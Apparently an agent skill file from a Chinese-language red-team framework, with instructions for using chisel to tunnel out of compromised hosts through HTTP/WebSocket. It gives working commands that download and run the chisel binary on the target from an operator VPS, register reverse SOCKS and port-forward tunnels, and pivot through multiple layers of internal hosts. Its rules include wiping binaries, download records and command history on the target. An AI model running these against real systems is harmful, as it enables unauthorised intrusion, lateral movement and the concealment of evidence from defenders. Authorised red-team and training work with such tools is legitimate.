---
name: chisel-tunnel
description: 把 TCP 塞进 HTTP/WebSocket 里跑的双向隧道：反向 SOCKS、单端口映射、多级跳板，专治只放行 80/443 的出网策略与反向代理
whenToUse: 手上只有命令执行（没有 WebShell、suo5 挂不上），或者目标出网只剩 HTTP/HTTPS；要把内网某个端口精确映射出来、要一条能反复用的 SOCKS 时
role: internal
enabled: true
---

# 用 chisel 在内网与公网之间拉一条隧道

<!-- forge:card -->
> **需要什么**：VPS 的公网地址 + 一个没被占用的高位端口，外加目标侧任意一处命令执行点
> **主要动作**：VPS 起 server（`--reverse` / `--socks5`）→ 目标侧跑 client 注册反向隧道 → 本机经 SOCKS 或映射端口进内网
> **怎么算成**：`curl --socks5-hostname` 或者 proxychains 真取回了内网页面，且隧道条目把目标侧那一端写明白
> **失败回退**：连不上先换 ws/wss，再换 443；端口被拦就改用 9443/8443 这类高位端口重注册
> **平台**：Windows 原生能跑；涉及 usr/bin、/root、DISPLAY= 的那几段请在 WSL 内执行，Windows 侧不认这些路径

## 先判断：这条隧道该不该由 chisel 来跑

能不能用 chisel，只看一个条件——**目标上有没有一处能让我执行命令**。有 RCE 就能把二进制送上去、就能起隧道，跟目标的 Web 长什么样没关系。

suo5 的门槛不一样：它要求先有 WebShell，然后走 HTTP 长连接，看起来像普通请求，这也是它更安静的原因。两条路的取舍：

- 手上已经有 WebShell 了 → 先走 suo5，噪声小，用户还能拿冰蝎/哥斯拉客户端自己复用；
- 只有命令执行，或者要从 shell/RCE 这一侧把内网反向拉出来 → 换 chisel；
- 目标只能主动外连、我这边连不进去 → 反向模式（`--reverse`）是唯一选项；
- 需求是"把内网某个固定端口映射到公网某个固定端口" → suo5 只给 SOCKS，这种活只有 chisel 干得利索；
- 噪声上 chisel 略高：WebSocket 的 upgrade 头比普通 GET 显眼，流量设备偶尔会挑出来，做完尽快收。

**什么时候别用它**：目标连 80/443 都出不去（全流量只走内网代理）、或者目标上根本跑不了二进制（纯 Web 沙箱、无执行权限的容器），这时候别在 chisel 上耗时间，回去找 Web 入口。

## 环境变量：每条命令之前先 source 一次

VPS 地址不写死，全部从本机配置里读：`$REDTEAM_VPS_HOST` 与 `$VPS_USER`。这份配置由 `bash $DSH_HOME/redteam/setup.sh` 首次写入（对应技能 `redteam-setup`），落在 `$DSH_HOME/.env`；老机器的位置可能是 `$HOME/.dsh/.env`，所以下面这行两个都试：

```bash
set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
```

一次都没配过的机器，先跑一遍 setup.sh，它顺手把 SSH 连通性和载荷服务也验掉了，省得后面在隧道上排查一个其实早就坏掉的通道。

## 手上有什么

只有一个二进制，服务端与客户端是同一个文件，Linux amd64，版本 v1.12.0，路径：

`$DSH_HOME/redteam/toolkit/chisel/chisel`

它已经同步到了 VPS 的载荷目录，目标机自己拉就行：`http://$REDTEAM_VPS_HOST:9100/chisel`。目标出不了网、只能内网横向时，就换个通道把这个文件送上去，别指望它自己下载。

## 四种跑法，按场景挑一种

| 场景 | 目标侧执行的命令 | 隧道落在哪 |
| --- | --- | --- |
| 反向 SOCKS（最常用） | `/tmp/c client $REDTEAM_VPS_HOST:9443 R:socks` | VPS 的 1080 |
| 反向端口（只要一个口） | `/tmp/c client $REDTEAM_VPS_HOST:9443 R:13389:10.0.0.5:3389` | VPS 的 13389 |
| 正向 SOCKS（我能连它） | `/tmp/c server -p 9443 --socks5` | 本机 127.0.0.1:1080 |
| 多级（借已有隧道） | 见最后一节 | 逐层追加 |

### 一、反向 SOCKS

顺序是固定的：**先在 VPS 上起服务端，再把客户端送进目标，最后回本机验**。反过来做必然白等。

```bash
# ① VPS 上，一定放进 tmux，SSH 一断前台进程就跟着没
tmux new -s chisel
$DSH_HOME/redteam/toolkit/chisel/chisel server -p 9443 --reverse --socks5
```

三个开关各自管什么：`--reverse` 允许客户端注册反向隧道，不加它反向映射会被直接拒掉；`--socks5` 打开内置 SOCKS5，客户端连上之后这个端口才真的开始监听；端口开着怕被人白用，就补一个 `--auth user:pass`。想让流量更像站点，可以再加 `--backend http://127.0.0.1:80`，把 Web 请求转给本地 80。

```bash
# ② 目标侧：拉二进制，然后起客户端
curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c
chmod +x /tmp/c
/tmp/c client $REDTEAM_VPS_HOST:9443 R:socks
```

`R:socks` 是反向 SOCKS 的写法。客户端一注册成功，VPS 上的 1080 就开始监听，那就是内网入口。

```bash
# ③ 本机验证：走临时配置，不动系统配置
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
```

`runs/proxychains-1080.conf` 里只写一行：`socks5 $REDTEAM_VPS_HOST 1080`。系统那套 `/etc/proxychains4.conf` 别改，用 `-f` 指到 runs/ 下的临时文件，演练完整个目录删掉就干净了。

### 二、反向端口映射

内网 10.0.0.5 上只想碰 3389、又不想为此开一条 SOCKS：

```bash
/tmp/c client $REDTEAM_VPS_HOST:9443 R:13389:10.0.0.5:3389
```

映射通了之后，本机 `rdesktop $REDTEAM_VPS_HOST:13389` 连到的就是那台内网机器的 3389，中间不再需要代理链。

### 三、正向 SOCKS

目标不方便外联、而我本来就能直连它时，把两端角色对调：服务端放在目标上，客户端留在自己这边。

```bash
/tmp/c server -p 9443 --socks5          # 目标侧
chisel client <target>:9443 1080:socks  # 本方
```

本地 1080 起来后，proxychains 指向 127.0.0.1:1080 即可。

### 四、多级

已经有 A 隧道（比如 suo5 → 127.0.0.1:1080）时，可以顺着 A 把 chisel 送进第二层主机 B，分两步走更稳：

```bash
# 透过 A 在 B 上落二进制
proxychains4 -f runs/proxychains-1080.conf ssh user@10.0.0.6 \
  "curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c; chmod +x /tmp/c"

# 让 B 再注册一条反向隧道（R:socks2 会落在 VPS 的第二个端口）
proxychains4 -f runs/proxychains-1080.conf ssh user@10.0.0.6 \
  "nohup /tmp/c client $REDTEAM_VPS_HOST:9443 R:socks2 >/dev/null 2>&1 &"
```

每多一层，就多一条隧道记录、多写一段实测出来的可达网段——别把上一层的 reach 直接抄到下一层。

## 和别的技能怎么分工

- 有 WebShell、只要一条 SOCKS → `suo5-tunnel`，比 chisel 安静；
- 要长期挂在自有 VPS 上、还要做稳定的端口映射 → `frp-tunnel`，比 chisel 耐跑；
- 目标上连一条命令都还没有 → 先去 `shell-handler` / `vps-reverse-shell` 拿到第一条命令执行，chisel 才有地方落；
- 把 chisel 当默认手段是错的：suo5 走不通（没 Web 入口、纯 shell 环境）时再切过来，这样流量特征也最少。

## 纪律

1. **进程必须挂住**。SSH 一断，前台跑的 chisel 跟着死。`tmux` 或者 `nohup ... &`，二选一。
2. **公网服务端必须加认证**。9443 这类端口天天被扫，`--auth user:pass` 一定要加；活干完 `pkill` 收掉，别让服务端在公网过夜。
3. **端口挑高位**。80/443 在 VPS 上往往早被别的站点占了，用 9443/8443；VPS 的安全组和本机防火墙都要放行同一个端口，否则客户端注册得上、回连却不通，很容易以为是 chisel 坏了。
4. **目标侧别留特征**。`/tmp/c` 用完删掉，路径里别带 chisel 字样；下载记录和命令历史顺手清一下。
5. **别拿自己 VPS 上的代理冒充突破**。登记时 `entry_kind` 说不清目标侧那一端，这条一律按"不算突破"处理。

## 落库（不做等于没打成）

**隧道条目** —— `forge_route_add`，下面六项缺一项这条记录就废：

| 字段 | 填什么 |
| --- | --- |
| `kind` | 固定 `chisel` |
| `listen` | 用户真能连到的地址，如 `$REDTEAM_VPS_HOST:1080` 或 `127.0.0.1:1080` |
| `entry` | 目标侧入口，如 `10.0.0.6 上的 /tmp/c 客户端 → VPS:9443` |
| `reach` | 现场验出来的网段，如 `10.0.0.0/24`；没验到就留空，别猜 |
| `entry_kind` | `target-outbound`（目标反弹、或目标上跑 client）/ `target-http`（经目标 WebShell）/ `target-agent`（经已控进程）；只在自己 VPS 上开代理写 `self-only`，会被标成不算突破 |
| `command` | 服务端与客户端两段命令原文都贴上 |

**连通性** —— `curl --socks5-hostname <listen> http://<内网目标>/`，或者 `proxychains4 -f ... curl ...`。取回内网页面才算隧道成立，随后 `forge_session_check` 把状态回写。

**得分** —— 隧道能到内网，记 `forge_scoreboard_hit`（`boundary`，evidence 写成「隧道地址｜可达网段｜验过的内网目标」）；顺着它横向到别的机器，再记 `server-host`。

**交给用户的形态** —— 一条能直接粘的 `socks5://<listen>`，或者 `ssh -D`、frp 映射到用户自己机器的做法；地址端口写清，并说明这条隧道已经跨过了靶标边界。

**每步留痕** —— `forge_pipeline_add`，`stage_code=boundary-logical`，`tool` 填命令原文，`result` 填回显摘要。
